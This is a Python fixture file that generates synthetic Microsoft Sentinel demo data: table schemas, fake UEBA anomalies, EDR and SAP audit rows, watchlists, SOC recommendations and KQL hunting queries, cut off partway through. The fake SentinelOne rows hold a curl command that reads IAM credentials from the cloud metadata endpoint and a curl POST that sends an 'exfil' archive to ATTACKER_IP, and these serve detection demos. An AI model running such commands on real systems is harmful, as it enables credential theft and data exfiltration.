"""Extended synthetic Microsoft Sentinel control-plane, UEBA, SAP/Multi-EDR & governance fixtures.

Used exclusively when operating against the synthetic Demo Workspace (`contoso-global-sec-ws`).
Contains 100% synthetic Contoso identifiers — zero live tenant or customer strings.
"""
from __future__ import annotations

from typing import Any, Callable


def _demo_consts() -> dict[str, str]:
    from app import demo_catalog as dc

    return {
        "ATTACKER_IP": dc.ATTACKER_IP,
        "AZURE_PROD_STORAGE": dc.AZURE_PROD_STORAGE,
        "AZURE_VM_HOST": dc.AZURE_VM_HOST,
        "AZURE_VM_IP": dc.AZURE_VM_IP,
        "DEMO_RESOURCE_GROUP": dc.DEMO_RESOURCE_GROUP,
        "SCANNER_IP": dc.SCANNER_IP,
        "VICTIM_AWS_IP": dc.VICTIM_AWS_IP,
        "VICTIM_HOST": dc.VICTIM_HOST,
        "VICTIM_ROLE_ARN": dc.VICTIM_ROLE_ARN,
        "VICTIM_UPN": dc.VICTIM_UPN,
    }

DEMO_EXTENSION_TABLE_METADATA: dict[str, dict[str, Any]] = {
    "SentinelHealth": {
        "plan": "Analytics",
        "retention_days": 90,
        "daily_gb": 0.05,
        "is_billable": False,
        "solution": "SecurityInsights",
        "columns": [
            ("TimeGenerated", "datetime"),
            ("OperationName", "string"),
            ("SentinelResourceType", "string"),
            ("SentinelResourceKind", "string"),
            ("SentinelResourceName", "string"),
            ("SentinelResourceId", "string"),
            ("Status", "string"),
            ("Description", "string"),
            ("ExtendedProperties", "dynamic"),
        ],
        "sample_dynamic_keys": {"ExtendedProperties": ["ErrorCode", "QueryDurationMs", "RetryCount"]},
    },
    "SentinelAudit": {
        "plan": "Analytics",
        "retention_days": 90,
        "daily_gb": 0.02,
        "is_billable": False,
        "solution": "SecurityInsights",
        "columns": [
            ("TimeGenerated", "datetime"),
            ("OperationName", "string"),
            ("SentinelResourceType", "string"),
            ("SentinelResourceName", "string"),
            ("CallerIpAddress", "string"),
            ("CallerName", "string"),
            ("Status", "string"),
            ("Description", "string"),
            ("ExtendedProperties", "dynamic"),
        ],
        "sample_dynamic_keys": {"ExtendedProperties": ["OriginalState", "UpdatedState"]},
    },
    "Anomalies": {
        "plan": "Analytics",
        "retention_days": 90,
        "daily_gb": 0.08,
        "is_billable": False,
        "solution": "SecurityInsights",
        "columns": [
            ("TimeGenerated", "datetime"),
            ("RuleName", "string"),
            ("RuleStatus", "string"),
            ("Score", "real"),
            ("UserPrincipalName", "string"),
            ("UserInsights", "dynamic"),
            ("DeviceInsights", "dynamic"),
            ("ActivityInsights", "dynamic"),
            ("AnomalyDetails", "string"),
            ("Entities", "dynamic"),
            ("Tactics", "string"),
            ("Techniques", "string"),
        ],
        "sample_dynamic_keys": {},
    },
    "IdentityInfo": {
        "plan": "Analytics",
        "retention_days": 90,
        "daily_gb": 0.04,
        "is_billable": False,
        "solution": "BehaviorAnalytics",
        "columns": [
            ("TimeGenerated", "datetime"),
            ("AccountUPN", "string"),
            ("AccountName", "string"),
            ("AccountDisplayName", "string"),
            ("Department", "string"),
            ("JobTitle", "string"),
            ("BlastRadius", "string"),
            ("IsAccountEnabled", "bool"),
            ("AssignedRoles", "dynamic"),
            ("GroupMembership", "dynamic"),
            ("City", "string"),
            ("Country", "string"),
        ],
        "sample_dynamic_keys": {},
    },
    "SentinelOneActivities_CL": {
        "plan": "Analytics",
        "retention_days": 90,
        "daily_gb": 0.22,
        "is_billable": True,
        "solution": "SentinelOne",
        "columns": [
            ("TimeGenerated", "datetime"),
            ("AgentName_s", "string"),
            ("ActivityType_s", "string"),
            ("User_s", "string"),
            ("ProcessName_s", "string"),
            ("CommandLine_s", "string"),
            ("DstIp_s", "string"),
            ("DstPort_d", "int"),
            ("Sha256_s", "string"),
            ("MitigationStatus_s", "string"),
        ],
        "sample_dynamic_keys": {},
    },
    "SentinelOneThreats_CL": {
        "plan": "Analytics",
        "retention_days": 90,
        "daily_gb": 0.08,
        "is_billable": True,
        "solution": "SentinelOne",
        "columns": [
            ("TimeGenerated", "datetime"),
            ("AgentComputerName_s", "string"),
            ("ThreatName_s", "string"),
            ("Classification_s", "string"),
            ("ConfidenceLevel_s", "string"),
            ("IncidentStatus_s", "string"),
            ("InitiatedBy_s", "string"),
            ("FilePath_s", "string"),
            ("Sha256_s", "string"),
            ("Storyline_s", "string"),
        ],
        "sample_dynamic_keys": {},
    },
    "SAPBTPAuditLog_CL": {
        "plan": "Analytics",
        "retention_days": 365,
        "daily_gb": 0.14,
        "is_billable": True,
        "solution": "SAP",
        "columns": [
            ("TimeGenerated", "datetime"),
            ("SystemId_s", "string"),
            ("SAPUser_s", "string"),
            ("TransactionCode_s", "string"),
            ("ABAPProgram_s", "string"),
            ("TerminalIp_s", "string"),
            ("MessageId_s", "string"),
            ("AuditText_s", "string"),
            ("Severity_s", "string"),
        ],
        "sample_dynamic_keys": {},
    },
    "SailPointISC_Events_CL": {
        "plan": "Analytics",
        "retention_days": 365,
        "daily_gb": 0.10,
        "is_billable": True,
        "solution": "SailPoint",
        "columns": [
            ("TimeGenerated", "datetime"),
            ("ActorName_s", "string"),
            ("TargetUpn_s", "string"),
            ("Operation_s", "string"),
            ("Entitlement_s", "string"),
            ("SourceApp_s", "string"),
            ("SourceIp_s", "string"),
            ("Status_s", "string"),
        ],
        "sample_dynamic_keys": {},
    },
}


def build_demo_extension_rows(ago: Callable[..., str]) -> dict[str, list[dict[str, Any]]]:
    """Generate cohesive synthetic rows for the 10 extension tables."""
    c = _demo_consts()
    ATTACKER_IP = c["ATTACKER_IP"]
    AZURE_PROD_STORAGE = c["AZURE_PROD_STORAGE"]
    AZURE_VM_HOST = c["AZURE_VM_HOST"]
    AZURE_VM_IP = c["AZURE_VM_IP"]
    VICTIM_AWS_IP = c["VICTIM_AWS_IP"]
    VICTIM_HOST = c["VICTIM_HOST"]
    VICTIM_ROLE_ARN = c["VICTIM_ROLE_ARN"]
    VICTIM_UPN = c["VICTIM_UPN"]
    sentinel_health_rows: list[dict[str, Any]] = [
        *[
            {
                "TimeGenerated": ago(hours=h, minutes=12),
                "OperationName": "Data fetch status change",
                "SentinelResourceType": "DataConnector",
                "SentinelResourceKind": "ThreatIntelligenceTaxii",
                "SentinelResourceName": "ThreatIntelligence-TAXIIConnector",
                "SentinelResourceId": "conn-taxii-primary",
                "Status": "Failure",
                "Description": "Data fetch failed: remote TAXII 2.1 collection returned HTTP 401/timeout after 3 retries.",
                "ExtendedProperties": {"ErrorCode": "TAXIIFetchFailed", "RetryCount": 3},
            }
            for h in range(1, 25)
        ],
        *[
            {
                "TimeGenerated": ago(hours=h * 3, minutes=20),
                "OperationName": "Scheduled analytics rule run",
                "SentinelResourceType": "AnalyticsRule",
                "SentinelResourceKind": "Scheduled",
                "SentinelResourceName": "Cross-Cloud IAM Role Enumeration Burst",
                "SentinelResourceId": "rule-iam-role-enum-burst",
                "Status": "Failure",
                "Description": "Rule's scheduled run failed after numerous attempts due to KQL query timeout exceeding 5 minutes.",
                "ExtendedProperties": {"ErrorCode": "QueryTimeout", "QueryDurationMs": 300120},
            }
            for h in range(1, 7)
        ],
        *[
            {
                "TimeGenerated": ago(hours=h * 4, minutes=5),
                "OperationName": "Scheduled analytics rule run",
                "SentinelResourceType": "AnalyticsRule",
                "SentinelResourceKind": "Scheduled",
                "SentinelResourceName": "High Volume of Denied API Calls from EC2 Instance",
                "SentinelResourceId": "rule-aws-ec2-denied-burst",
                "Status": "Failure",
                "Description": "Rule's scheduled run failed: semantic error or workspace throttling during union evaluation.",
                "ExtendedProperties": {"ErrorCode": "PartialSemanticFailure", "QueryDurationMs": 182400},
            }
            for h in range(1, 6)
        ],
        {
            "TimeGenerated": ago(hours=2, minutes=40),
            "OperationName": "Automation rule run",
            "SentinelResourceType": "AutomationRule",
            "SentinelResourceKind": "AutomationRule",
            "SentinelResourceName": "Legacy-ThreatIntel-Enrichment-Trigger",
            "SentinelResourceId": "auto-legacy-ti-trigger",
            "Status": "Failure",
            "Description": "Playbook trigger failed: target Logic App workflow is in Disabled state or missing role assignment.",
            "ExtendedProperties": {"ErrorCode": "PlaybookDisabled"},
        },
        {
            "TimeGenerated": ago(minutes=30),
            "OperationName": "Scheduled analytics rule run",
            "SentinelResourceType": "AnalyticsRule",
            "SentinelResourceKind": "Scheduled",
            "SentinelResourceName": "Password Spray Followed by Anomalous Token Sign-In",
            "SentinelResourceId": "rule-cloudpivot-spray-token",
            "Status": "Success",
            "Description": "Rule executed successfully, generating 1 alert(s).",
            "ExtendedProperties": {"QueryDurationMs": 2140},
        },
    ]

    sentinel_audit_rows: list[dict[str, Any]] = [
        {
            "TimeGenerated": ago(days=2, hours=4),
            "OperationName": "Microsoft.SecurityInsights/alertRules/Write",
            "SentinelResourceType": "AnalyticsRule",
            "SentinelResourceName": "Suspicious AWS S3 Enumeration",
            "CallerIpAddress": "198.51.100.200",
            "CallerName": "seceng-lead@contoso.com",
            "Status": "Success",
            "Description": "Analytics rule threshold updated from >= 5 to >= 15 events.",
            "ExtendedProperties": {"OriginalState": "Enabled", "UpdatedState": "Enabled"},
        },
        {
            "TimeGenerated": ago(days=5, hours=9),
            "OperationName": "Microsoft.SecurityInsights/alertRules/Write",
            "SentinelResourceType": "AnalyticsRule",
            "SentinelResourceName": "Threat Intelligence Map IP Entity to Network Session",
            "CallerIpAddress": "198.51.100.201",
            "CallerName": "svc-deploy-pipeline@contoso.com",
            "Status": "Success",
            "Description": "Analytics rule state changed from Enabled to Disabled during template migration.",
            "ExtendedProperties": {"OriginalState": "Enabled", "UpdatedState": "Disabled"},
        },
        {
            "TimeGenerated": ago(days=1, hours=6),
            "OperationName": "Microsoft.SecurityInsights/automationRules/Write",
            "SentinelResourceType": "AutomationRule",
            "SentinelResourceName": "Auto-Tag-VIP-Executive-Incidents",
            "CallerIpAddress": "198.51.100.200",
            "CallerName": "soc-lead@contoso.com",
            "Status": "Success",
            "Description": "Updated incident label actions for VIP_Executive_Users watchlist matches.",
            "ExtendedProperties": {"OriginalState": "Enabled", "UpdatedState": "Enabled"},
        },
    ]

    anomalies_rows: list[dict[str, Any]] = [
        {
            "TimeGenerated": ago(minutes=22),
            "RuleName": "Detect machine generated network beaconing behavior",
            "RuleStatus": "Production",
            "Score": 0.98,
            "UserPrincipalName": "",
            "UserInsights": {},
            "DeviceInsights": {"HostName": AZURE_VM_HOST, "SourceIp": AZURE_VM_IP},
            "ActivityInsights": {"BeaconIntervalSec": 60, "JitterPct": 4.2, "DestinationIp": ATTACKER_IP},
            "AnomalyDetails": f"Periodic 60s HTTPS egress beaconing detected from {AZURE_VM_HOST} ({AZURE_VM_IP}) to {ATTACKER_IP}:8443.",
            "Entities": [{"Type": "host", "HostName": AZURE_VM_HOST}, {"Type": "ip", "Address": ATTACKER_IP}],
            "Tactics": "CommandAndControl",
            "Techniques": "T1071.001",
        },
        {
            "TimeGenerated": ago(hours=1, minutes=45),
            "RuleName": "UEBA Anomalous STS AssumeRole Behavior in AwsCloudTrail",
            "RuleStatus": "Production",
            "Score": 0.94,
            "UserPrincipalName": VICTIM_UPN,
            "UserInsights": {"BlastRadius": "High", "IsVIP": True},
            "DeviceInsights": {"InstanceId": "i-0987fedc"},
            "ActivityInsights": {"AssumedRoleArn": VICTIM_ROLE_ARN, "FirstTimeSourceASN": "AS20473"},
            "AnomalyDetails": f"Role {VICTIM_ROLE_ARN} replayed from external ASN AS20473 ({ATTACKER_IP}) never seen in 30d baseline.",
            "Entities": [{"Type": "account", "UserPrincipalName": VICTIM_UPN}, {"Type": "ip", "Address": ATTACKER_IP}],
            "Tactics": "PrivilegeEscalation, CredentialAccess",
            "Techniques": "T1078.004",
        },
        {
            "TimeGenerated": ago(hours=2, minutes=10),
            "RuleName": "UEBA Anomalous Sign In",
            "RuleStatus": "Production",
            "Score": 0.91,
            "UserPrincipalName": VICTIM_UPN,
            "UserInsights": {"BlastRadius": "High", "Department": "Cloud Platform Engineering"},
            "DeviceInsights": {},
            "ActivityInsights": {"FirstTimeCountry": "NL", "FirstTimeISP": "Choopa/Vultr"},
            "AnomalyDetails": f"Interactive & non-interactive token sign-in for {VICTIM_UPN} from anomalous geo/ISP ({ATTACKER_IP}).",
            "Entities": [{"Type": "account", "UserPrincipalName": VICTIM_UPN}, {"Type": "ip", "Address": ATTACKER_IP}],
            "Tactics": "InitialAccess",
            "Techniques": "T1078",
        },
        {
            "TimeGenerated": ago(hours=5, minutes=15),
            "RuleName": "Anomalous user activities in Office Exchange",
            "RuleStatus": "Production",
            "Score": 0.79,
            "UserPrincipalName": "finance-director@contoso.com",
            "UserInsights": {"BlastRadius": "Medium", "Department": "Finance"},
            "DeviceInsights": {},
            "ActivityInsights": {"NewInboxForwardingRule": True, " unusualMailItemsAccessed": 184},
            "AnomalyDetails": "Unusual spike in MailItemsAccessed followed by inbox rule creation on finance-director@contoso.com.",
            "Entities": [{"Type": "account", "UserPrincipalName": "finance-director@contoso.com"}],
            "Tactics": "Collection, DefenseEvasion",
            "Techniques": "T1114.002, T1564.008",
        },
    ]

    identity_info_rows: list[dict[str, Any]] = [
        {
            "TimeGenerated": ago(hours=3),
            "AccountUPN": VICTIM_UPN,
            "AccountName": "alex",
            "AccountDisplayName": "Alex Rivera (Principal Cloud Architect)",
            "Department": "Cloud Platform Engineering",
            "JobTitle": "Principal Cloud Architect",
            "BlastRadius": "High",
            "IsAccountEnabled": True,
            "AssignedRoles": ["Application Administrator", "Cloud Device Administrator"],
            "GroupMembership": ["SG-AWS-Prod-Admins", "SG-Azure-KeyVault-Operators", "VIP-Engineering-Leads"],
            "City": "Chicago",
            "Country": "United States",
        },
        {
            "TimeGenerated": ago(hours=3),
            "AccountUPN": "finance-director@contoso.com",
            "AccountName": "finance-director",
            "AccountDisplayName": "Morgan Patel (VP Finance Operations)",
            "Department": "Finance",
            "JobTitle": "VP Finance Operations",
            "BlastRadius": "High",
            "IsAccountEnabled": True,
            "AssignedRoles": [],
            "GroupMembership": ["SG-SAP-Finance-Approvers", "SG-VIP-Executives"],
            "City": "New York",
            "Country": "United States",
        },
        {
            "TimeGenerated": ago(hours=3),
            "AccountUPN": "former-contractor@contoso.com",
            "AccountName": "former-contractor",
            "AccountDisplayName": "Jordan Blake (Offboarded Contractor)",
            "Department": "External IT",
            "JobTitle": "Systems Consultant",
            "BlastRadius": "Medium",
            "IsAccountEnabled": True,
            "AssignedRoles": [],
            "GroupMembership": ["SG-VPN-Users"],
            "City": "Austin",
            "Country": "United States",
        },
    ]

    s1_activities_rows: list[dict[str, Any]] = [
        {
            "TimeGenerated": ago(hours=2, minutes=18),
            "AgentName_s": VICTIM_HOST,
            "ActivityType_s": "ProcessCreation",
            "User_s": "appuser",
            "ProcessName_s": "curl",
            "CommandLine_s": "curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/ProdWorkerRole",
            "DstIp_s": "169.254.169.254",
            "DstPort_d": 80,
            "Sha256_s": "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855",
            "MitigationStatus_s": "Unmitigated",
        },
        {
            "TimeGenerated": ago(minutes=14),
            "AgentName_s": AZURE_VM_HOST,
            "ActivityType_s": "NetworkOutbound",
            "User_s": "ubuntu",
            "ProcessName_s": "curl",
            "CommandLine_s": f"curl -k -X POST https://{ATTACKER_IP}:8443/upload --data-binary @/tmp/.cache/exfil-bundle-q4.tar.gz",
            "DstIp_s": ATTACKER_IP,
            "DstPort_d": 8443,
            "Sha256_s": "9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08",
            "MitigationStatus_s": "FlaggedSuspicious",
        },
    ]

    s1_threats_rows: list[dict[str, Any]] = [
        {
            "TimeGenerated": ago(minutes=13),
            "AgentComputerName_s": AZURE_VM_HOST,
            "ThreatName_s": "Linux.CredentialHarvester.IMDS",
            "Classification_s": "Credential Theft / Exfiltration",
            "ConfidenceLevel_s": "malicious",
            "IncidentStatus_s": "unresolved",
            "InitiatedBy_s": "behavioral_ai",
            "FilePath_s": "/tmp/.cache/exfil-bundle-q4.tar.gz",  # noqa: S108  # nosec B108
            "Sha256_s": "9f86d081884c7d659a2feaa0c55ad015a3bf4f1b2b0b822cd15d6c15b0f00a08",
            "Storyline_s": "SL-8841-VM00001-EXFIL",
        },
    ]

    sap_audit_rows: list[dict[str, Any]] = [
        {
            "TimeGenerated": ago(hours=3, minutes=12),
            "SystemId_s": "PRD_S4H",
            "SAPUser_s": "ALEX_ADMIN",
            "TransactionCode_s": "SM59",
            "ABAPProgram_s": "RSBDCOS0",
            "TerminalIp_s": ATTACKER_IP,
            "MessageId_s": "AUW",
            "AuditText_s": f"Sensitive RFC destination modified and OS command report RSBDCOS0 invoked in PRD_S4H from {ATTACKER_IP}.",
            "Severity_s": "High",
        },
    ]

    sailpoint_rows: list[dict[str, Any]] = [
        {
            "TimeGenerated": ago(hours=1, minutes=50),
            "ActorName_s": VICTIM_UPN,
            "TargetUpn_s": "svc-sap-batch@contoso.com",
            "Operation_s": "Entitlement_Add",
            "Entitlement_s": "SAP_ALL_EMERGENCY_BYPASS",
            "SourceApp_s": "SAP S/4HANA Production",
            "SourceIp_s": ATTACKER_IP,
            "Status_s": "Passed",
        },
    ]

    return {
        "SentinelHealth": sentinel_health_rows,
        "SentinelAudit": sentinel_audit_rows,
        "Anomalies": anomalies_rows,
        "IdentityInfo": identity_info_rows,
        "SentinelOneActivities_CL": s1_activities_rows,
        "SentinelOneThreats_CL": s1_threats_rows,
        "SAPBTPAuditLog_CL": sap_audit_rows,
        "SailPointISC_Events_CL": sailpoint_rows,
    }


def list_demo_soc_recommendations() -> list[dict[str, Any]]:
    """Synthetic Microsoft Sentinel `recommendations` (SOC Optimization) catalog."""
    return [
        {
            "id": "socrec-xdr-dup-deviceproc",
            "title": "Stop ingesting data into DeviceProcessEvents logs",
            "category": "CostOptimization",
            "bucket": "xdr_duplicate_ingestion",
            "priority": "High",
            "state": "Active",
            "table_name": "DeviceProcessEvents",
            "daily_gb": 12.4,
            "description": "DeviceProcessEvents is already available for 30 days in Unified Defender XDR Advanced Hunting without double-billing Sentinel Analytics ingestion.",
            "recommended_action": "Keep only alert-backing summaries or route raw XDR hunting queries via Defender XDR while retaining high-signal alerts in Sentinel.",
        },
        {
            "id": "socrec-xdr-dup-devicenet",
            "title": "Stop ingesting data into DeviceNetworkEvents logs",
            "category": "CostOptimization",
            "bucket": "xdr_duplicate_ingestion",
            "priority": "High",
            "state": "Active",
            "table_name": "DeviceNetworkEvents",
            "daily_gb": 9.8,
            "description": "Duplicate Defender for Endpoint network telemetry ingested into Sentinel Analytics alongside Unified Defender XDR.",
            "recommended_action": "Filter noisy RFC1918 health probes via DCR transformKql or switch bulk retention to Auxiliary/Basic plan.",
        },
        {
            "id": "socrec-aad-capolicies-trim",
            "title": "Configure data ingestion in your AADNonInteractiveUserSignInLogs table",
            "category": "CostOptimization",
            "bucket": "column_trim",
            "priority": "High",
            "state": "Active",
            "table_name": "AADNonInteractiveUserSignInLogs",
            "daily_gb": 11.2,
            "description": "The ConditionalAccessPolicies and AuthenticationProcessingDetails columns account for ~48% of AADNonInteractiveUserSignInLogs byte volume.",
            "recommended_action": "Apply workspace DCR transform: source | where ResultType != '0' or ConditionalAccessStatus != 'success' | project-away ConditionalAccessPolicies",
            "suggested_transform_kql": "source | project-away ConditionalAccessPolicies, AuthenticationProcessingDetails",
        },
        {
            "id": "socrec-signin-capolicies-trim",
            "title": "Configure data ingestion in your SigninLogs table",
            "category": "CostOptimization",
            "bucket": "column_trim",
            "priority": "Medium",
            "state": "Active",
            "table_name": "SigninLogs",
            "daily_gb": 4.6,
            "description": "The ConditionalAccessPolicies dynamic array in SigninLogs repeats every evaluated policy on every interactive sign-in.",
            "recommended_action": "Project-away verbose ConditionalAccessPolicies JSON on benign Status=0 sign-ins where ConditionalAccessStatus == 'success'.",
            "suggested_transform_kql": "source | extend ConditionalAccessPolicies = iff(ResultType == '0' and ConditionalAccessStatus == 'success', dynamic([]), ConditionalAccessPolicies)",
        },
        {
            "id": "socrec-tier-legacyproxy",
            "title": "Low usage of LegacyProxy_CL table",
            "category": "DataValueOptimization",
            "bucket": "tier_migration",
            "priority": "High",
            "state": "Active",
            "table_name": "LegacyProxy_CL",
            "daily_gb": 42.0,
            "description": "We have observed that there are 0 Analytics Rules or Hunting Queries referencing LegacyProxy_CL in the last 30 days.",
            "recommended_action": "Migrate table plan from Analytics to Basic ($0.50/GB) or Auxiliary ($0.10/GB) for compliance retention.",
        },
        {
            "id": "socrec-tier-anomalies",
            "title": "Low usage of Anomalies table",
            "category": "CoverageOptimization",
            "bucket": "coverage_gap",
            "priority": "Medium",
            "state": "Active",
            "table_name": "Anomalies",
            "daily_gb": 0.08,
            "description": "48 ML Anomaly rules are generating high-score findings (Score >= 0.90), but 0 Scheduled Analytics Rules correlate the Anomalies table.",
            "recommended_action": "Promote high-score Anomalies (network beaconing, anomalous STS AssumeRole) into correlated Scheduled detections.",
        },
        {
            "id": "socrec-sap-erp-fraud",
            "title": "Coverage improvement against ERP (SAP) Financial Process Manipulation",
            "category": "ThreatBasedCoverage",
            "bucket": "coverage_gap",
            "priority": "High",
            "state": "Active",
            "table_name": "SAPBTPAuditLog_CL",
            "daily_gb": 0.14,
            "description": "SAPBTPAuditLog_CL is actively ingested, but sensitive transaction codes (SM59, SE38, SU01) lack active NRT/Scheduled detections.",
            "recommended_action": "Enable SAP Sensitive Transaction & RFC Destination Modification detection rule.",
        },
    ]


def list_demo_watchlists_catalog() -> list[dict[str, Any]]:
    """Rich synthetic Sentinel Watchlists catalog for Watchlist Studio & TTL Governance."""
    c = _demo_consts()
    VICTIM_UPN = c["VICTIM_UPN"]
    SCANNER_IP = c["SCANNER_IP"]
    return [
        {
            "alias": "VIP_Executive_Users",
            "display_name": "VIP Executive & Crown-Jewel Architects",
            "search_key": "UserPrincipalName",
            "provider": "Microsoft",
            "category": "Identity Context",
            "updated_at": "2026-11-26T18:30:00Z",
            "days_since_update": 1,
            "ttl_policy_days": 90,
            "governance_status": "healthy",
            "referenced_by_rules": ["Password Spray Followed by Anomalous Token Sign-In", "Auto-Tag-VIP-Executive-Incidents"],
            "items": [
                {"UserPrincipalName": VICTIM_UPN, "Role": "Principal Cloud Architect", "Tier": "CrownJewel", "ExpiresUtc": "2027-03-01T00:00:00Z"},
                {"UserPrincipalName": "finance-director@contoso.com", "Role": "VP Finance Operations", "Tier": "Executive", "ExpiresUtc": "2027-03-01T00:00:00Z"},
                {"UserPrincipalName": "ciso@contoso.com", "Role": "Chief Information Security Officer", "Tier": "Executive", "ExpiresUtc": "2027-06-01T00:00:00Z"},
            ],
        },
        {
            "alias": "Foreign_Travel_Exceptions",
            "display_name": "Approved Foreign Travel Conditional Access Exceptions",
            "search_key": "UserPrincipalName",
            "provider": "Microsoft",
            "category": "Suppression / Exception",
            "updated_at": "2026-06-15T14:20:00Z",
            "days_since_update": 165,
            "ttl_policy_days": 30,
            "governance_status": "stale_ttl_expired",
            "governance_finding": "2 travel exception entries expired >120 days ago and are still suppressing Non-US Impossible Travel alerts!",
            "referenced_by_rules": ["Impossible Travel Across Geo-Distant Regions"],
            "items": [
                {"UserPrincipalName": "sales-vp@contoso.com", "Country": "DE", "ReturnDateUtc": "2026-06-28T00:00:00Z", "Ticket": "CHG-88210"},
                {"UserPrincipalName": "devrel-lead@contoso.com", "Country": "JP", "ReturnDateUtc": "2026-07-10T00:00:00Z", "Ticket": "CHG-88402"},
            ],
        },
        {
            "alias": "PenTest_Retest_AllowList_2025",
            "display_name": "External Red-Team Penetration Retest IP Allowlist",
            "search_key": "IPAddress",
            "provider": "Custom",
            "category": "Allowlist",
            "updated_at": "2025-08-01T13:48:00Z",
            "days_since_update": 483,
            "ttl_policy_days": 14,
            "governance_status": "stale_ttl_expired",
            "governance_finding": "External pentest engagement ended 15+ months ago; third-party cloud IPs may have been reassigned to unrelated tenants!",
            "referenced_by_rules": ["External Recon Port Sweep"],
            "items": [
                {"IPAddress": "203.0.113.88", "Engagement": "Q3-2025 External Retest", "EndedUtc": "2025-08-15T00:00:00Z"},
                {"IPAddress": "203.0.113.89", "Engagement": "Q3-2025 External Retest", "EndedUtc": "2025-08-15T00:00:00Z"},
            ],
        },
        {
            "alias": "AuthorizedScanners",
            "display_name": "Authorized Vulnerability Scanners",
            "search_key": "IPAddress",
            "provider": "Microsoft",
            "category": "Protected Infrastructure",
            "updated_at": "2026-11-10T09:00:00Z",
            "days_since_update": 17,
            "ttl_policy_days": 180,
            "governance_status": "protected",
            "referenced_by_rules": ["Suspicious AWS S3 Enumeration"],
            "items": [
                {"IPAddress": SCANNER_IP, "Scanner": "Qualys-Enterprise-Scanner-01", "Owner": "VulnMgmt"},
            ],
        },
        {
            "alias": "Critical_Infrastructure_Hosts",
            "display_name": "Tier-0 Core Network & Bastion Infrastructure Hosts",
            "search_key": "IPAddress",
            "provider": "Microsoft",
            "category": "Protected Infrastructure",
            "updated_at": "2026-11-01T12:00:00Z",
            "days_since_update": 26,
            "ttl_policy_days": 180,
            "governance_status": "protected",
            "referenced_by_rules": ["Cross-Cloud IAM Role Enumeration Burst"],
            "items": [
                {"IPAddress": "10.50.1.10", "Asset": "core-bastion-01", "Zone": "Tier-0"},
                {"IPAddress": "10.50.12.40", "Asset": "core-dns-01", "Zone": "Tier-0"},
            ],
        },
        {
            "alias": "SAP_Sensitive_Transactions",
            "display_name": "SAP S/4HANA Critical Transactions & ABAP Reports",
            "search_key": "TransactionCode",
            "provider": "Microsoft",
            "category": "SAP ERP Security",
            "updated_at": "2026-10-18T16:00:00Z",
            "days_since_update": 40,
            "ttl_policy_days": 365,
            "governance_status": "healthy",
            "referenced_by_rules": ["SAP Sensitive Transaction & OS Command Execution"],
            "items": [
                {"TransactionCode": "SM59", "Risk": "Critical", "Description": "RFC Destinations configuration"},
                {"TransactionCode": "SE38", "Risk": "High", "Description": "ABAP Editor direct program execution"},
                {"TransactionCode": "SU01", "Risk": "Critical", "Description": "SAP User Maintenance & SAP_ALL assignment"},
            ],
        },
        {
            "alias": "Terminated_Employees",
            "display_name": "HR Recent Offboarded & Terminated Identities (30d)",
            "search_key": "UserPrincipalName",
            "provider": "Microsoft",
            "category": "Identity Context",
            "updated_at": "2026-11-25T23:00:00Z",
            "days_since_update": 2,
            "ttl_policy_days": 30,
            "governance_status": "healthy",
            "referenced_by_rules": ["Post-Offboarding Account Sign-In Attempt"],
            "items": [
                {"UserPrincipalName": "former-contractor@contoso.com", "TerminationDate": "2026-11-18", "Manager": "it-ops@contoso.com"},
            ],
        },
        {
            "alias": "Domain_Controllers",
            "display_name": "Tier-0 Active Directory Domain Controllers",
            "search_key": "HostName",
            "provider": "Microsoft",
            "category": "Protected Infrastructure",
            "updated_at": "2026-11-20T17:00:00Z",
            "days_since_update": 7,
            "ttl_policy_days": 180,
            "governance_status": "protected",
            "referenced_by_rules": ["Suspicious NTDS.dit Access"],
            "items": [
                {"HostName": "dc01-corp", "Tier": "Tier-0", "Region": "eastus2"},
                {"HostName": "dc02-corp", "Tier": "Tier-0", "Region": "westus2"},
            ],
        },
    ]


def list_demo_saved_searches_and_functions() -> list[dict[str, Any]]:
    """Synthetic Log Analytics `savedSearches` covering KQL Functions/Parsers, Hunts, and Livestreams."""
    return [
        {
            "id": "fn-sap-audit-norm",
            "display_name": "Normalize SAP BTP & S/4HANA Sensitive Audit Events",
            "category": "SAPFunctions",
            "function_alias": "fn_SAPSensitiveAudit",
            "function_parameters": "lookback:timespan=24h",
            "kind": "kql_function",
            "query": (
                "SAPBTPAuditLog_CL\n"
                "| where TimeGenerated > ago(24h)\n"
                "| join kind=inner (_GetWatchlist('SAP_Sensitive_Transactions')) on $left.TransactionCode_s == $right.TransactionCode\n"
                "| project TimeGenerated, SystemId_s, SAPUser_s, TransactionCode_s, ABAPProgram_s, TerminalIp_s, Severity_s, AuditText_s"
            ),
        },
        {
            "id": "fn-soc-vip-signins",
            "display_name": "SOC Enrich Sign-Ins with VIP & BlastRadius Context",
            "category": "SOC Functions",
            "function_alias": "fn_EnrichVIPSignIns",
            "function_parameters": "",
            "kind": "kql_function",
            "query": (
                "SigninLogs\n"
                "| where TimeGenerated > ago(7d)\n"
                "| join kind=inner (IdentityInfo | where BlastRadius == 'High' | distinct AccountUPN, Department, BlastRadius) "
                "on $left.UserPrincipalName == $right.AccountUPN"
            ),
        },
        {
            "id": "fn-cloudtrail-priv-writes",
            "display_name": "AWS CloudTrail Non-ReadOnly External ASN Parser",
            "category": "Microsoft Sentinel Parser",
            "function_alias": "fn_CloudTrailExternalWrites",
            "function_parameters": "",
            "kind": "kql_function",
            "query": (
                "AWSCloudTrail\n"
                "| where ReadOnly == false\n"
                "| join kind=leftanti (_GetWatchlist('AuthorizedScanners')) on $left.SourceIpAddress == $right.IPAddress"
            ),
        },
        {
            "id": "hunt-multi-edr-imds-exfil",
            "display_name": "Multi-EDR (Defender + SentinelOne) IMDS & Archive Exfiltration Hunt",
            "category": "Hunting Queries",
            "function_alias": "",
            "function_parameters": "",
            "kind": "hunting_query",
            "tactics": ["CredentialAccess", "Exfiltration"],
            "techniques": ["T1552.005", "T1041"],
            "query": (
                "union isfuzzy=true\n"
                "  (DeviceProcessEvents | where ProcessCommandLine has_any ('169.254.169.254', 'exfil') | project TimeGenerated, Host=DeviceName, Source='MDE', Cmd=ProcessCommandLine),\n"
                "  (SentinelOneActivities_CL | where CommandLine_s has_any ('169.254.169.254', 'exfil') | project TimeGenerated, Host=AgentName_s, Source='SentinelOne', Cmd=CommandLine_s)"
            ),
        },
        {
            "id": "hunt-sailpoint-sap-priv-escalation",
            "display_name": "SailPoint Emergency SAP_ALL Entitlement Grant Followed by SAP SM59 Execution",
